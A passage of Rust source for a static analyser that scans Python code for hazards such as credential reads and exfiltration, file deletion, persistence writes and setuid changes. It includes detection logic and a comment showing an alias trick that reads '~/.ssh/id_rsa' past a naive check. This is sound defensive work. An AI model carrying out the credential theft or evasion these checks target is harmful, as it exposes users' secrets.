                &constants,
                call.args[0].clone(),
                0,
            );
            let attrs = constant_strings(&tokens, call.args[1].clone(), &constants);
            if modules.is_empty() || attrs.is_empty() {
                add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
                limit.get_or_insert(PythonAnalysisLimit::UnanalyzedSubprocessCommand);
            }
        }
        match assess_resource_exhaustion_call(&call.name, &tokens, &call.args) {
            ResourceAssessment::Hazard => add_reason(&mut reasons, reason::RESOURCE_EXHAUSTION),
            ResourceAssessment::Incomplete => {
                limit.get_or_insert(PythonAnalysisLimit::UnanalyzedResourceExpression);
            }
            ResourceAssessment::Clear => {}
        }
        if is_network_transmit_call(&call.name, &tokens, &call.args) {
            add_reason(&mut reasons, reason::NETWORK_TRANSMIT);
            network_sites.push(call);
        }
        match assess_protected_subprocess_delete(call, &tokens, &constants) {
            SubprocessAssessment::Hazard => {
                add_reason(&mut reasons, reason::PROTECTED_SUBPROCESS_DELETE);
                if call.indirect {
                    add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
                }
            }
            SubprocessAssessment::Incomplete => {
                limit.get_or_insert(PythonAnalysisLimit::UnanalyzedSubprocessCommand);
            }
            SubprocessAssessment::Clear => {}
        }
        if is_write_call(call, &tokens, &constants) {
            add_reason(&mut reasons, reason::FILE_WRITE);
            if call.indirect {
                add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
            }
            if let Some(path) = call_path_expression(call, &tokens, &paired.pairs) {
                if constant_strings(&tokens, path.clone(), &constants)
                    .iter()
                    .any(|value| is_persistence_path(value))
                {
                    add_reason(&mut reasons, reason::PERSISTENCE_WRITE);
                }
                write_paths.push(path);
            }
        }
        if is_delete_call(&call.name) {
            add_reason(&mut reasons, reason::FILE_DELETE);
            if call.indirect {
                add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
            }
            destructive_sites.push(call);
        }
        if is_setid_mode_call(call, &tokens) {
            add_reason(&mut reasons, reason::SETID_MODE);
            if call.indirect {
                add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
            }
        }
        if is_file_read_call(&call.name) {
            read_sites.push(call);
        }
        if is_credential_read(call, &tokens, &paired.pairs, &constants) {
            add_reason(&mut reasons, reason::CREDENTIAL_READ);
            if call.indirect {
                add_reason(&mut reasons, reason::CONSTANT_INDIRECTION);
            }
            credential_reads.push(call);
        }
    }

    for path in write_paths {
        if is_data_derived_traversal(&tokens, path, &constants, true) {
            add_reason(&mut reasons, reason::DATA_DERIVED_TRAVERSAL);
        }
    }
    for call in &destructive_sites {
        if call_path_expression(call, &tokens, &paired.pairs)
            .is_some_and(|path| is_data_derived_traversal(&tokens, path, &constants, true))
        {
            add_reason(&mut reasons, reason::DATA_DERIVED_TRAVERSAL);
        }
    }
    for call in &read_sites {
        if call_path_expression(call, &tokens, &paired.pairs)
            .is_some_and(|path| is_data_derived_traversal(&tokens, path, &constants, false))
        {
            add_reason(&mut reasons, reason::DATA_DERIVED_TRAVERSAL);
        }
    }
    for call in &credential_reads {
        if call_path_expression(call, &tokens, &paired.pairs)
            .is_some_and(|path| is_data_derived_traversal(&tokens, path, &constants, false))
        {
            add_reason(&mut reasons, reason::DATA_DERIVED_TRAVERSAL);
        }
    }

    let credential_values = credential_value_assignments(&tokens, &calls, &credential_reads);
    for call in &calls {
        if is_disclosure_call(&call.name)
            && call_contains_credential(call, &tokens, &credential_reads, &credential_values)
        {
            add_reason(&mut reasons, reason::CREDENTIAL_DISCLOSURE);
        }
    }
    for call in &network_sites {
        if call_contains_credential(call, &tokens, &credential_reads, &credential_values) {
            add_reason(&mut reasons, reason::CREDENTIAL_EXFILTRATION);
        }
    }

    reasons.sort_unstable();
    let status = if limit.is_some() {
        PythonAnalysisStatus::Incomplete
    } else if reasons.is_empty() {
        PythonAnalysisStatus::Safe
    } else {
        PythonAnalysisStatus::Hazard
    };
    PythonSourceAnalysis {
        status,
        reasons,
        input_bytes,
        analyzed_bytes,
        token_count,
        limit,
    }
}

/// A positive literal file effect for the minimum owner-state guard. Unknown
/// expressions produce no claim; normal Python hazard/judge analysis still
/// handles them. Strings and comments that merely contain source are data.
pub(crate) struct LiteralFileAccess {
    pub path: String,
    pub writes: bool,
    pub changes_tree: bool,
}

pub(crate) fn literal_file_accesses(source: &str) -> Vec<LiteralFileAccess> {
    let parsed = tokenize(source);
    if parsed.broken || parsed.analyzed_bytes != source.len() {
        return Vec::new();
    }
    let tokens = &parsed.tokens;
    let paired = pair_delimiters(tokens);
    if paired.limit.is_some() {
        return Vec::new();
    }
    let (aliases, constants, bare_aliases) = collect_bindings(tokens, &paired.pairs);
    let calls = collect_calls(tokens, &paired.pairs, &aliases, &bare_aliases, &constants);
    let mut effects = Vec::new();
    for call in calls {
        let changes_tree = is_delete_call(&call.name)
            || matches!(
                call.name.as_str(),
                "os.rename"
                    | "os.replace"
                    | "shutil.move"
                    | "Path.rename"
                    | "pathlib.Path.rename"
                    | "Path.replace"
                    | "pathlib.Path.replace"
            );
        let permission = matches!(
            call.name.as_str(),
            "os.chmod" | "os.chown" | "Path.chmod" | "pathlib.Path.chmod"
        );
        let writes = changes_tree || permission || is_write_call(&call, tokens, &constants);
        if !writes && !is_file_read_call(&call.name) {
            continue;
        }
        let target = call_path_expression(&call, tokens, &paired.pairs).or_else(|| {
            (changes_tree || permission)
                .then(|| call.args.first().cloned())
                .flatten()
        });
        if let Some(range) = target {
            for path in constant_strings(tokens, range, &constants) {
                effects.push(LiteralFileAccess {
                    path,
                    writes,
                    changes_tree,
                });
            }
        }
        // Moving/linking over a protected destination is a change too. Copy
        // sources are reads (and may be credentials), destinations are writes.
        let copy = matches!(
            call.name.as_str(),
            "shutil.copy" | "shutil.copy2" | "shutil.copyfile"
        );
        if copy || changes_tree {
            for (index, range) in call.args.iter().take(2).enumerate() {
                for path in constant_strings(tokens, range.clone(), &constants) {
                    effects.push(LiteralFileAccess {
                        path,
                        writes: !copy || index == 1,
                        changes_tree: changes_tree || index == 1,
                    });
                }
            }
        }
    }
    effects
}

/// Round 3, A (review #15333 rows 5 and 6, #15568; review #15564, #15567):
/// what a Python file names as data it reads, for the judge to read on
/// request.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PythonDataNames {
    /// Literal names, in source order, without repeats: an absolute one as
    /// written, a relative one as written for the caller to join to the
    /// folder the interpreter starts in.
    Names(Vec<String>),
    /// The file changes its folder or starts a process in another (the word
    /// `chdir` or `fchdir`, a `cwd=` keyword): its absolute names only, since
    /// a relative one may be opened elsewhere.
    MovesFolder(Vec<String>),
    /// The file changes its root (`chroot`), or the lexer stopped or could
    /// not pair the delimiters: nothing.
    Nothing,
}

/// The only names after `Path(…).` that read the file it names. Anything
/// else writes, creates, removes or lists it (`open` takes a mode this test
/// does not read), or names another file (`.with_suffix(…)`, `.with_name(…)`,
/// `.parent`, `.joinpath(…)`; review #15582).
const PATH_READS: &[&str] = &["read_text", "read_bytes"];

/// The data names of a Python source: the first argument of `open`,
/// `io.open`, `builtins.open`, `Path` or `pathlib.Path` when the whole
/// argument is one plain or raw string token (never adjacent literals, an
/// operator, a method or a subscript on it, an f-string or bytes). An `open`
/// whose mode writes, appends or creates (`w`, `a`, `x`), or whose mode is not
/// a literal, names nothing; so does a `Path(…)` with more than one argument,
/// joined with `/`, or followed by any name but one in [`PATH_READS`]. A comment, a
/// docstring and a name built at run time name nothing.
pub fn python_data_names(source: &str) -> PythonDataNames {
    let tokenized = tokenize(source);
    if tokenized.broken {
        return PythonDataNames::Nothing;
    }
    let tokens = tokenized.tokens;
    let paired = pair_delimiters(&tokens);
    if paired.limit.is_some() {
        return PythonDataNames::Nothing;
    }
    let word = |text: &str| {
        tokens
            .iter()
            .any(|token| token.kind == TokenKind::Identifier && token.text == text)
    };
    if word("chroot") {
        return PythonDataNames::Nothing;
    }
    // A `cwd=` keyword argument: after `(` or `,`, never an assignment.
    let moves_folder = word("chdir")
        || word("fchdir")
        || tokens.iter().enumerate().any(|(index, token)| {
            token.kind == TokenKind::Identifier
                && token.text == "cwd"
                && token_is(&tokens, index + 1, "=")
                && previous_significant(&tokens, index)
                    .is_some_and(|before| matches!(tokens[before].text.as_str(), "(" | ","))
        });
    let (aliases, constants, bare_aliases) = collect_bindings(&tokens, &paired.pairs);
    let calls = collect_calls(&tokens, &paired.pairs, &aliases, &bare_aliases, &constants);
    let mut names: Vec<String> = Vec::new();
    for call in calls
        .iter()
        .filter(|call| !call.indirect && !call.from_import_fallback)
    {
        let opens = matches!(call.name.as_str(), "open" | "io.open" | "builtins.open");
        let path = matches!(call.name.as_str(), "Path" | "pathlib.Path");
        if !opens && !path {
            continue;
        }
        // Line breaks inside the parentheses are not part of an argument; a
        // trailing comma after one leaves an empty range.
        let args: Vec<Range<usize>> = call
            .args
            .iter()
            .map(|range| trim_newlines(&tokens, range.clone()))
            .filter(|range| !range.is_empty())
            .collect();
        let Some(value) = args
            .first()
            .and_then(|range| single_string(&tokens, range.clone()))
        else {
            continue;
        };
        if opens && !read_mode(&tokens, &args) {
            continue;
        }
        if path
            && (args.len() != 1
                || token_is(&tokens, call.close + 1, "/")
                || (token_is(&tokens, call.close + 1, ".")
                    && !tokens.get(call.close + 2).is_some_and(|method| {
                        method.kind == TokenKind::Identifier
                            && PATH_READS.contains(&method.text.as_str())
                    })))
        {
            continue;
        }
        if value.is_empty()
            || value.ends_with('/')
            || value.starts_with('~')
            || value.contains("://")
            || value.chars().any(char::is_control)
            || (moves_folder && !value.starts_with('/'))
            || names.contains(&value)
        {
            continue;
        }
        names.push(value);
    }
    if moves_folder {
        PythonDataNames::MovesFolder(names)
    } else {
        PythonDataNames::Names(names)
    }
}

/// The value of an argument that is one plain or raw (`r`, `u`) string token
/// and nothing else.
fn single_string(tokens: &[Token], range: Range<usize>) -> Option<String> {
    let selected: Vec<&Token> = tokens
        .get(range)?
        .iter()
        .filter(|token| token.kind != TokenKind::Newline)
        .collect();
    let (raw, string) = match selected.as_slice() {
        [string] => (false, *string),
        [prefix, string]
            if prefix.kind == TokenKind::Identifier
                && matches!(prefix.text.as_str(), "r" | "R" | "u" | "U") =>
        {
            (matches!(prefix.text.as_str(), "r" | "R"), *string)
        }
        _ => return None,
    };
    if string.kind != TokenKind::String {
        return None;
    }
    if raw {
        return Some(string.text.clone());
    }
    // A named escape is not decoded here.
    (!string.text.contains("\\N{")).then(|| decode_simple_escapes(&string.text))
}

/// Whether an `open` call reads: no mode, or a literal mode without `w`, `a`
/// or `x` (the second positional argument or `mode=`).
fn read_mode(tokens: &[Token], args: &[Range<usize>]) -> bool {
    let keyword = |range: &Range<usize>| {
        tokens
            .get(range.start)
            .is_some_and(|token| token.kind == TokenKind::Identifier)
            && token_is(tokens, range.start + 1, "=")
    };
    let mode = args
        .iter()
        .find(|range| keyword(range) && token_is(tokens, range.start, "mode"))
        .map(|range| range.start + 2..range.end)
        .or_else(|| args.get(1).filter(|range| !keyword(range)).cloned());
    let Some(mode) = mode else {
        return true;
    };
    single_string(tokens, mode).is_some_and(|mode| !mode.contains(['w', 'a', 'x']))
}

fn tokenize(source: &str) -> Tokenized {
    tokenize_with(source, false)
}

/// [`tokenize`], where `fields` reads an f-string whose replacement fields
/// [`f_string_field_tokens`] accepts as the tuple of those fields, not as a
/// limit. Only the read-only proof asks for it.
fn tokenize_with(source: &str, fields: bool) -> Tokenized {
    let bytes = source.as_bytes();
    let scan_end = bytes.len().min(MAX_SOURCE_BYTES);
    let mut tokens = Vec::new();
    let mut index = 0;
    let mut limit = (bytes.len() > scan_end).then_some(PythonAnalysisLimit::SourceBytes);
    let mut broken = limit.is_some();

    while index < scan_end {
        let byte = bytes[index];
        if byte == b'\n' {
            tokens.push(Token {
                kind: TokenKind::Newline,
                text: "\n".to_owned(),
            });
            index += 1;
        } else if byte.is_ascii_whitespace() {
            index += 1;
        } else if byte == b'#' {
            while index < scan_end && bytes[index] != b'\n' {
                index += 1;
            }
        } else if byte == b'\'' || byte == b'"' {
            let f_string = has_f_string_prefix(bytes, index);
            let raw_string = has_raw_string_prefix(bytes, index);
            let quote = byte;
            let triple =
                index + 2 < scan_end && bytes[index + 1] == quote && bytes[index + 2] == quote;
            index += if triple { 3 } else { 1 };
            let content_start = index;
            let mut closed = false;
            while index < scan_end {
                if bytes[index] == b'\\' {
                    index = (index + 2).min(scan_end);
                    continue;
                }
                if bytes[index] == quote
                    && (!triple
                        || (index + 2 < scan_end
                            && bytes[index + 1] == quote
                            && bytes[index + 2] == quote))
                {
                    let content_end = index;
                    if !raw_string
                        && contains_named_unicode_escape(&bytes[content_start..content_end])
                    {
                        limit.get_or_insert(PythonAnalysisLimit::UnanalyzedStringEscape);
                    }
                    index += if triple { 3 } else { 1 };
                    closed = true;
                    let content = &bytes[content_start..content_end];
                    if f_string && contains_f_string_interpolation(content) {
                        // The prefix was read as a name just before the
                        // quote; the tuple stands in for the whole literal.
                        let field_tokens = f_string_field_tokens(content)
                            .filter(|_| fields)
                            .filter(|_| {
                                tokens.last().is_some_and(|prefix| {
                                    prefix.kind == TokenKind::Identifier
                                        && matches!(
                                            prefix.text.to_ascii_lowercase().as_str(),
                                            "f" | "fr" | "rf"
                                        )
                                })
                            });
                        if let Some(field_tokens) = field_tokens {
                            tokens.pop();
                            tokens.extend(field_tokens);
                            break;
                        }
                        limit.get_or_insert(PythonAnalysisLimit::UnanalyzedInterpolation);
                    }
                    tokens.push(Token {
                        kind: TokenKind::String,
                        text: String::from_utf8_lossy(content).into_owned(),
                    });
                    break;
                }
                index += 1;
            }
            if !closed {
                tokens.push(Token {
                    kind: TokenKind::String,
                    text: String::from_utf8_lossy(&bytes[content_start..scan_end]).into_owned(),
                });
                limit.get_or_insert(PythonAnalysisLimit::UnterminatedString);
                broken = true;
                index = scan_end;
            }
        } else if byte >= 0x80 {
            // Python permits Unicode identifiers. This bounded lexer does not
            // normalize or resolve them, so refuse a Safe result rather than
            // letting a Unicode alias hide a supported hazardous call.
            limit.get_or_insert(PythonAnalysisLimit::NonAsciiSyntax);
            broken = true;
            index += source[index..]
                .chars()
                .next()
                .map(char::len_utf8)
                .unwrap_or(1);
        } else if is_ident_start(byte) {
            let start = index;
            index += 1;
            while index < scan_end && is_ident_continue(bytes[index]) {
                index += 1;
            }
            tokens.push(Token {
                kind: TokenKind::Identifier,
                text: String::from_utf8_lossy(&bytes[start..index]).into_owned(),
            });
        } else if byte.is_ascii_digit() {
            let start = index;
            index += 1;
            while index < scan_end
                && (bytes[index].is_ascii_alphanumeric()
                    || bytes[index] == b'_'
                    || bytes[index] == b'.')
            {
                index += 1;
            }
            tokens.push(Token {
                kind: TokenKind::Number,
                text: String::from_utf8_lossy(&bytes[start..index]).into_owned(),
            });
        } else {
            let start = index;
            index += 1;
            if index < scan_end
                && matches!(
                    (byte, bytes[index]),
                    (b'=', b'=')
                        | (b'!', b'=')
                        | (b'<', b'=')
                        | (b'>', b'=')
                        | (b'*', b'*')
                        | (b'/', b'/')
                        | (b':', b'=')
                        | (b'+', b'=')
                        | (b'-', b'=')
                        | (b'|', b'|')
                        | (b'&', b'&')
                        | (b'-', b'>')
                )
            {
                index += 1;
            }
            tokens.push(Token {
                kind: TokenKind::Symbol,
                text: String::from_utf8_lossy(&bytes[start..index]).into_owned(),
            });
        }

        if tokens.len() >= MAX_TOKENS {
            limit.get_or_insert(PythonAnalysisLimit::Tokens);
            broken = true;
            break;
        }
    }
    Tokenized {
        tokens,
        analyzed_bytes: index,
        limit,
        broken,
    }
}

fn is_ident_start(byte: u8) -> bool {
    byte == b'_' || byte.is_ascii_alphabetic()
}

fn is_ident_continue(byte: u8) -> bool {
    is_ident_start(byte) || byte.is_ascii_digit()
}

fn has_f_string_prefix(bytes: &[u8], quote_index: usize) -> bool {
    let mut start = quote_index;
    while start > 0 && quote_index - start < 2 && bytes[start - 1].is_ascii_alphabetic() {
        start -= 1;
    }
    let prefix = bytes[start..quote_index]
        .iter()
        .map(u8::to_ascii_lowercase)
        .collect::<Vec<_>>();
    prefix.as_slice() == b"f" || prefix.as_slice() == b"fr" || prefix.as_slice() == b"rf"
}

fn has_raw_string_prefix(bytes: &[u8], quote_index: usize) -> bool {
    let mut start = quote_index;
    while start > 0 && quote_index - start < 2 && bytes[start - 1].is_ascii_alphabetic() {
        start -= 1;
    }
    let prefix = bytes[start..quote_index]
        .iter()
        .map(u8::to_ascii_lowercase)
        .collect::<Vec<_>>();
    matches!(prefix.as_slice(), b"r" | b"br" | b"rb" | b"fr" | b"rf")
}

fn contains_named_unicode_escape(content: &[u8]) -> bool {
    let mut index = 0;
    while index < content.len() {
        if content[index] != b'\\' || index + 1 >= content.len() {
            index += 1;
        } else if content[index + 1] == b'\\' {
            index += 2;
        } else if content[index + 1] == b'N' && content.get(index + 2).copied() == Some(b'{') {
            return true;
        } else {
            index += 2;
        }
    }
    false
}

/// Round 3 (a), review #16932: the replacement fields of an f-string the
/// read-only proof may read, as the tokens of a tuple `(field, …,)`. Each
/// field is a name with `.attribute`s and no space, then an optional `!r`,
/// `!s` or `!a` and a format spec with no nested field; `{{` and `}}` are
/// text. The proof then checks each name and attribute as it checks any
/// other (a bound name, a listed data member). As a tuple the string is
/// never a constant, so a path built from it is never a cleared write
/// target. `None` for any other field: a call, a subscript, an operator, a
/// `=` debug field, a nested field, a lone brace.
fn f_string_field_tokens(content: &[u8]) -> Option<Vec<Token>> {
    let text = std::str::from_utf8(content).ok()?;
    let symbol = |text: &str| Token {
        kind: TokenKind::Symbol,
        text: text.to_owned(),
    };
    let mut tokens = vec![symbol("(")];
    let mut rest = text;
    while let Some(at) = rest.find(['{', '}']) {
        let brace = rest.as_bytes()[at];
        if rest.as_bytes().get(at + 1) == Some(&brace) {
            rest = &rest[at + 2..];
            continue;
        }
        if brace == b'}' {
            return None;
        }
        let close = at + 1 + rest[at + 1..].find(['{', '}'])?;
        if rest.as_bytes()[close] != b'}' {
            return None;
        }
        let field = &rest[at + 1..close];
        let end = field
            .find(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '.'))
            .unwrap_or(field.len());
        let (expression, tail) = field.split_at(end);
        let tail = match tail.strip_prefix('!') {
            Some(conversion) => {
                let mut chars = conversion.chars();
                if !matches!(chars.next(), Some('r' | 's' | 'a')) {
                    return None;
                }
                chars.as_str()
            }
            None => tail,
        };
        if !(tail.is_empty() || tail.starts_with(':')) {
            return None;
        }
        for (position, part) in expression.split('.').enumerate() {
            if position > 0 {
                tokens.push(symbol("."));
            }
            if !part.bytes().next().is_some_and(is_ident_start) {
                return None;
            }
            tokens.push(Token {
                kind: TokenKind::Identifier,
                text: part.to_owned(),
            });
        }
        tokens.push(symbol(","));
        rest = &rest[close + 1..];
    }
    tokens.push(symbol(")"));
    Some(tokens)
}

fn contains_f_string_interpolation(content: &[u8]) -> bool {
    let mut index = 0;
    while index < content.len() {
        if (content[index] == b'{' || content[index] == b'}')
            && index + 1 < content.len()
            && content[index + 1] == content[index]
        {
            index += 2;
        } else if content[index] == b'{' || content[index] == b'}' {
            return true;
        } else {
            index += 1;
        }
    }
    false
}

#[derive(Debug)]
struct Pairs {
    pairs: Vec<Option<usize>>,
    limit: Option<PythonAnalysisLimit>,
}

fn pair_delimiters(tokens: &[Token]) -> Pairs {
    let mut pairs = vec![None; tokens.len()];
    let mut stack = Vec::<(usize, u8)>::new();
    let mut limit = None;
    for (index, token) in tokens.iter().enumerate() {
        let bytes = token.text.as_bytes();
        let Some(&byte) = bytes.first() else {
            continue;
        };
        if token.kind != TokenKind::Symbol {
            continue;
        }
        if matches!(byte, b'(' | b'[' | b'{') && bytes.len() == 1 {
            if stack.len() >= MAX_NESTING_DEPTH {
                limit = Some(PythonAnalysisLimit::NestingDepth);
                break;
            }
            stack.push((index, byte));
        } else if matches!(byte, b')' | b']' | b'}') && bytes.len() == 1 {
            let expected = match byte {
                b')' => b'(',
                b']' => b'[',
                _ => b'{',
            };
            match stack.last().copied() {
                Some((open, kind)) if kind == expected => {
                    stack.pop();
                    pairs[open] = Some(index);
                    pairs[index] = Some(open);
                }
                _ => {
                    limit.get_or_insert(PythonAnalysisLimit::UnbalancedDelimiter);
                    break;
                }
            }
        }
    }
    if limit.is_none() && !stack.is_empty() {
        limit = Some(PythonAnalysisLimit::UnbalancedDelimiter);
    }
    Pairs { pairs, limit }
}

/// Maximum distinct alias/constant values retained per identifier so later
/// benign assignments cannot clobber earlier hazardous bindings (`H28-01`)
/// while preventing combinatorial blowup on adversarial inputs.
const MAX_BINDING_VALUES: usize = 8;

type AliasMap = HashMap<String, Vec<String>>;
type ConstantMap = HashMap<String, Vec<String>>;

/// Multi-valued aliases, string constants, and the aliases augmented with
/// bare from-imported names (each from-imported name also bound to its bare
/// imported name; see [`CallSite::from_import_fallback`]).
type Bindings = (AliasMap, ConstantMap, AliasMap);

fn push_unique_binding(map: &mut HashMap<String, Vec<String>>, key: String, val: String) {
    let entry = map.entry(key).or_default();
    if entry.len() < MAX_BINDING_VALUES && !entry.contains(&val) {
        entry.push(val);
    }
}

fn plain_literal_import_name(tokens: &[Token], range: Range<usize>) -> Option<String> {
    let range = trim_newlines(tokens, range);
    if range.end != range.start + 1 {
        return None;
    }
    let token = tokens.get(range.start)?;
    if token.kind != TokenKind::String || token.text.contains('\\') {
        return None;
    }
    Some(token.text.clone())
}

fn collect_bindings(tokens: &[Token], pairs: &[Option<usize>]) -> Bindings {
    let mut aliases: AliasMap = HashMap::new();
    let mut constants: ConstantMap = HashMap::new();
    let mut from_bare: AliasMap = HashMap::new();
    // The `import` keyword of a `from X import Y` statement: it is part of
    // that statement, never a plain `import` of its own (U25, review #13527).
    // Reading it again rebound `Y` to its bare name, so every name-matched
    // reason missed a from-imported call (`from os import unlink`).
    let mut from_import_keyword = None;
    let mut index = 0;
    while index < tokens.len() {
        if token_is(tokens, index, "import") && from_import_keyword != Some(index) {
            // `import a, b.c as d`: every module of the list.
            let mut cursor = index + 1;
            loop {
                let (module, end) = read_dotted_ident(tokens, cursor);
                let Some(module) = module else {
                    break;
                };
                cursor = end;
                if token_is(tokens, end, "as")
                    && tokens
                        .get(end + 1)
                        .is_some_and(|t| t.kind == TokenKind::Identifier)
                {
                    push_unique_binding(&mut aliases, tokens[end + 1].text.clone(), module);
                    cursor = end + 2;
                } else {
                    let top = module.split('.').next().unwrap_or(&module).to_owned();
                    push_unique_binding(&mut aliases, top.clone(), top);
                }
                if token_is(tokens, cursor, ",") {
                    cursor += 1;
                } else {
                    break;
                }
            }
        } else if token_is(tokens, index, "from") {
            let (module, mut cursor) = read_dotted_ident(tokens, index + 1);
            if let Some(module) = module
                && token_is(tokens, cursor, "import")
            {
                from_import_keyword = Some(cursor);
                cursor += 1;
                // `from X import (a, b as c)` may span lines.
                let parenthesised = token_is(tokens, cursor, "(");
                if parenthesised {
                    cursor += 1;
                }
                let skip_newlines = |mut cursor: usize| {
                    while parenthesised
                        && tokens
                            .get(cursor)
                            .is_some_and(|t| t.kind == TokenKind::Newline)
                    {
                        cursor += 1;
                    }
                    cursor
                };
                loop {
                    cursor = skip_newlines(cursor);
                    if !(cursor < tokens.len()
                        && tokens[cursor].kind == TokenKind::Identifier
                        && !token_is(tokens, cursor, "as"))
                    {
                        break;
                    }
                    let name = tokens[cursor].text.clone();
                    cursor += 1;
                    let alias = if token_is(tokens, cursor, "as")
                        && tokens
                            .get(cursor + 1)
                            .is_some_and(|t| t.kind == TokenKind::Identifier)
                    {
                        cursor += 1;
                        let value = tokens[cursor].text.clone();
                        cursor += 1;
                        value
                    } else {
                        name.clone()
                    };
                    push_unique_binding(&mut aliases, alias.clone(), format!("{module}.{name}"));
                    push_unique_binding(&mut from_bare, alias, name);
                    cursor = skip_newlines(cursor);
                    if token_is(tokens, cursor, ",") {
                        cursor += 1;
                    } else {
                        break;
                    }
                }
            }
        }

        if tokens
            .get(index)
            .is_some_and(|t| t.kind == TokenKind::Identifier)
            && token_is(tokens, index + 1, "=")
        {
            let end = expression_end(tokens, pairs, index + 2);
            for value in constant_strings(tokens, index + 2..end, &constants) {
                push_unique_binding(&mut constants, tokens[index].text.clone(), value);
            }
            if token_is(tokens, index + 2, "getattr")
                && token_is(tokens, index + 3, "(")
                && let Some(close) = pairs.get(index + 3).copied().flatten()
            {
                let args = split_args(index + 3, close, tokens, pairs);
                let mut bound = false;
                if args.len() >= 2 {
                    let modules =
                        module_expressions(tokens, pairs, &aliases, &constants, args[0].clone(), 0);
                    let attrs = constant_strings(tokens, args[1].clone(), &constants);
                    for module in &modules {
                        for attribute in &attrs {
                            push_unique_binding(
                                &mut aliases,
                                tokens[index].text.clone(),
                                format!("{module}.{attribute}"),
                            );
                            bound = true;
                        }
                    }
                }
                // R22-Y-02: Track 3rd-arg default callable even when `bound`
                // resolved a potentially missing attribute on `obj` or `os`.
                if args.len() >= 3 {
                    for default_callee in
                        callable_expressions(tokens, pairs, &aliases, &constants, args[2].clone())
                    {
                        if !bound {
                            push_unique_binding(
                                &mut aliases,
                                tokens[index].text.clone(),
                                default_callee,
                            );
                        } else {
                            push_unique_binding(
                                &mut from_bare,
                                tokens[index].text.clone(),
                                default_callee,
                            );
                        }
                    }
                }
            } else if let (Some(rhs), rhs_end) = read_dotted_ident(tokens, index + 2)
                && rhs_end == end
                && (rhs.contains('.')
                    || aliases.contains_key(&rhs)
                    || matches!(
                        rhs.as_str(),
                        "eval" | "exec" | "compile" | "open" | "__import__" | "getattr"
                    ))
                && !matches!(rhs.as_str(), "True" | "False" | "None")
            {
                // R22-Y-03 / H28-01: Track all function-value aliases (e.g. `run = os.system`)
                // without overwriting earlier bindings.
                for resolved in canonical_names(&rhs, &aliases) {
                    if !resolved.is_empty() && resolved != tokens[index].text {
                        push_unique_binding(&mut aliases, tokens[index].text.clone(), resolved);
                    }
                }
            }
        }
        index += 1;
    }
    // H28-01: retain Python builtin identity in `bare_aliases` when a binding
    // shadows/clobbers a builtin name (e.g. `open('~/.ssh/id_rsa'); open = os.path.basename`)
    // so hazard checks (`analyze_python_source`) still see the builtin via
    // `from_import_fallback`, while `python_data_names` keeps reading only
    // qualified non-fallback sites (`from codecs import open` stays `codecs.open`).
    for builtin in ["open", "eval", "exec", "compile", "__import__", "getattr"] {
        if aliases.contains_key(builtin) {
            push_unique_binding(&mut from_bare, builtin.to_owned(), builtin.to_owned());
        }
    }
    let mut bare_aliases = aliases.clone();
    for (key, values) in from_bare {
        for value in values {
            push_unique_binding(&mut bare_aliases, key.clone(), value);
        }
    }
    (aliases, constants, bare_aliases)
}

fn read_dotted_ident(tokens: &[Token], start: usize) -> (Option<String>, usize) {
    if !tokens
        .get(start)
        .is_some_and(|t| t.kind == TokenKind::Identifier)
    {
        return (None, start);
    }
    let mut parts = vec![tokens[start].text.clone()];
    let mut cursor = start + 1;
    while token_is(tokens, cursor, ".")
        && tokens
            .get(cursor + 1)
            .is_some_and(|t| t.kind == TokenKind::Identifier)
    {
        parts.push(tokens[cursor + 1].text.clone());
        cursor += 2;
    }
    (Some(parts.join(".")), cursor)
}

fn line_end(tokens: &[Token], start: usize) -> usize {
    let mut cursor = start;
    while cursor < tokens.len()
        && tokens[cursor].kind != TokenKind::Newline
        && !token_is(tokens, cursor, ";")
    {
        cursor += 1;
    }
    cursor
}

fn expression_end(tokens: &[Token], pairs: &[Option<usize>], start: usize) -> usize {
    let mut cursor = start;
    while cursor < tokens.len() {
        if let Some(close) = pairs.get(cursor).copied().flatten()
            && close > cursor
        {
            cursor = close + 1;
            continue;
        }
        if tokens[cursor].kind == TokenKind::Newline
            || token_is(tokens, cursor, ";")
            || token_is(tokens, cursor, ",")
            || matches!(tokens[cursor].text.as_str(), ")" | "]" | "}")
        {
            break;
        }
        cursor += 1;
    }
    cursor
}

fn collect_calls(
    tokens: &[Token],
    pairs: &[Option<usize>],
    aliases: &AliasMap,
    bare_aliases: &AliasMap,
    constants: &ConstantMap,
) -> Vec<CallSite> {
    let mut calls = Vec::new();
    for open in 0..tokens.len() {
        if !token_is(tokens, open, "(") {
            continue;
        }
        let Some(close) = pairs.get(open).copied().flatten() else {
            continue;
        };
        if close < open {
            continue;
        }
        let qualified = infer_callees(open, tokens, pairs, aliases, constants, 0);
        let bare: Vec<(String, bool)> = if bare_aliases != aliases {
            infer_callees(open, tokens, pairs, bare_aliases, constants, 0)
                .into_iter()
                .filter(|site| !qualified.contains(site))
                .collect()
        } else {
            Vec::new()
        };
        let args = split_args(open, close, tokens, pairs);
        for ((name, indirect), from_import_fallback) in qualified
            .into_iter()
            .map(|site| (site, false))
            .chain(bare.into_iter().map(|site| (site, true)))
        {
            calls.push(CallSite {
                name,
                open,
                close,
                args: args.clone(),
                indirect,
                from_import_fallback,
            });
        }
        // R22-Y-02: Also analyze the 3rd-arg default callable of `getattr(obj, attr, default)(...)`.
        if let Some(prev) = previous_significant(tokens, open)
            && token_is(tokens, prev, ")")
            && let Some(inner_open) = pairs.get(prev).copied().flatten()
            && inner_open < prev
            && infer_callees(inner_open, tokens, pairs, aliases, constants, 0)
                .iter()
                .any(|(inner_name, _)| {
                    canonical_names(inner_name, aliases)
                        .iter()
                        .any(|c| c == "getattr" || c == "builtins.getattr")
                })
        {
            let inner_args = split_args(inner_open, prev, tokens, pairs);
            if inner_args.len() >= 3 {
                for default_name in
                    callable_expressions(tokens, pairs, aliases, constants, inner_args[2].clone())
                {
                    calls.push(CallSite {
                        name: default_name,
                        open,
                        close,
                        args: args.clone(),
                        indirect: true,
                        from_import_fallback: false,
                    });
                }
            }
        }
    }
    calls
}

fn split_args(
    open: usize,
    close: usize,
    tokens: &[Token],
    pairs: &[Option<usize>],
) -> Vec<Range<usize>> {
    let mut args = Vec::new();
    let mut start = open + 1;
    let mut cursor = start;
    while cursor < close {
        if let Some(nested_close) = pairs.get(cursor).copied().flatten()
